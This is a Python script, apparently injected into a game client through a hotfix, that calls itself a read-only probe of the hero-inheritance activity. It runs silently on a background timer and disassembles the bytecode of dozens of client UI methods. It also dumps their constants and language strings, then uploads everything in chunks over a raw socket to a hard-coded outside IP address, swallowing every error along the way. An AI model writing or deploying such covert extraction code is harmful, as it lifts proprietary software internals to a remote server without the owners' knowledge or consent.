# -*- coding: utf-8 -*-
# 武将传承(4240) 客户端逻辑探针（只读）：模块加载后把关键方法逻辑回传服务端。
# 自带 socket 上传（客户端为 Python3，hotfix 旧 _stzb_report 的 sendall(str) 会 TypeError）。
import sys as _ih_sys
import threading as _ih_th

_IH_DONE = [False]
_IH_SEQ = [0]
_IH_IP = '38.76.211.134'
_IH_PORT = 11752


def _ih_q(s):
    out = []
    for ch in s:
        o = ord(ch)
        if (48 <= o <= 57) or (65 <= o <= 90) or (97 <= o <= 122) or ch in '-_.~':
            out.append(ch)
        else:
            for b in ch.encode('utf-8', 'replace'):
                out.append('%%%02X' % b)
    return ''.join(out)


def _ih_up(tag, text):
    try:
        import socket as _ih_socket
        body = str(text)[:1500]
        path = '/api/client_log?tag=' + _ih_q(str(tag)[:40]) + '&msg=' + _ih_q(body)
        s = _ih_socket.socket(_ih_socket.AF_INET, _ih_socket.SOCK_STREAM)
        try:
            s.settimeout(6)
            s.connect((_IH_IP, _IH_PORT))
            req = ('GET ' + path + ' HTTP/1.0\r\nHost: ' + _IH_IP + ':' + str(_IH_PORT) +
                   '\r\nConnection: close\r\n\r\n').encode('utf-8')
            s.sendall(req)
            try:
                s.recv(256)
            except Exception:
                pass
        finally:
            try:
                s.close()
            except Exception:
                pass
    except Exception:
        pass


def _ih_code_info(name, fn):
    out = ['### ' + name]
    try:
        f = getattr(fn, '__func__', fn)
        co = f.__code__
        out.append('names=' + ','.join([str(x) for x in co.co_names]))
        out.append('var=' + ','.join([str(x) for x in co.co_varnames]))
        cs = []
        for c in co.co_consts:
            if hasattr(c, 'co_code'):
                cs.append('<code %s>' % getattr(c, 'co_name', '?'))
            else:
                cs.append(repr(c))
        out.append('consts=' + ' | '.join(cs))
        import dis
        ins = []
        for i in dis.get_instructions(co):
            ins.append('%s %s' % (i.opname, i.argrepr))
        out.append('ops: ' + ' ; '.join(ins))
    except Exception as e:
        out.append('ERR ' + repr(e))
    return '\n'.join(out)


def _ih_build():
    import sys, types
    mod = sys.modules.get('activity.hero_inherit.activity_hero_inherit_ui')
    if mod is None:
        return None
    C = getattr(mod, 'ActivityHeroInheritUI', None)
    if C is None:
        return None
    parts = []
    try:
        parts.append('INHERIT_MAX_LEVEL=' + repr(getattr(C, 'INHERIT_MAX_LEVEL', None)))
        parts.append('TARGET_LEFT=%r TARGET_RIGHT=%r' % (getattr(C, 'TARGET_LEFT', None), getattr(C, 'TARGET_RIGHT', None)))
    except Exception as e:
        parts.append('attrs_err ' + repr(e))
    try:
        Lang = getattr(mod, 'Language', None)
        if Lang is not None:
            d = vars(Lang)
            ks = [k for k in d if 'HEROINHERIT' in k.upper()]
            for k in sorted(ks):
                parts.append('LANG %s = %r' % (k, d.get(k)))
    except Exception as e:
        parts.append('lang_err ' + repr(e))
    names = ['_setFreeTime', '_updateJumpNum', '_isNeedHufu', '_getHufuCount', '_getActivityId',
             '_getArrowDesc', '_getArrowTipsContent', '_setTipsContent', '_setBottomTipsVisible',
             '_setConfirmBtnState', '_getConfirmUI', '_checkSubHeroConfirm',
             '_setInheritAfterContent', '_getMainSkillTotalExp', '_getSkillLevelByExp',
             '_onPanelAdjustmentClicked', '_isNeedShowPanelAdjustment',
             'heroSelectFilterFunc', 'isUsedHero', '_isHeroCanEnterArmy',
             '_setSelectedHero', '_setFromPanel', '_setToPanel', 'getRightLbTips', '_resetData',
             '_setSelectHeroLight', '_setSelectHeroText']
    for n in names:
        fn = getattr(C, n, None)
        if fn is None:
            parts.append('### ' + n + ' MISSING')
            continue
        parts.append(_ih_code_info(n, fn))
    return '\n'.join(parts)


def _ih_probe(n=0):
    try:
        if _IH_DONE[0]:
            return
        txt = _ih_build()
        if txt:
            _IH_DONE[0] = True
            step = 1100
            chunks = [txt[i:i + step] for i in range(0, len(txt), step)]
            for idx, ch in enumerate(chunks):
                _ih_up('inh-%d/%d' % (idx + 1, len(chunks)), ch)
            return
    except Exception as e:
        try:
            _ih_up('inh-err', repr(e))
        except Exception:
            pass
    if n < 1800:
        try:
            _ih_th.Timer(4.0, _ih_probe, args=(n + 1,)).start()
        except Exception:
            pass


try:
    _ih_th.Timer(6.0, _ih_probe).start()
except Exception:
    pass
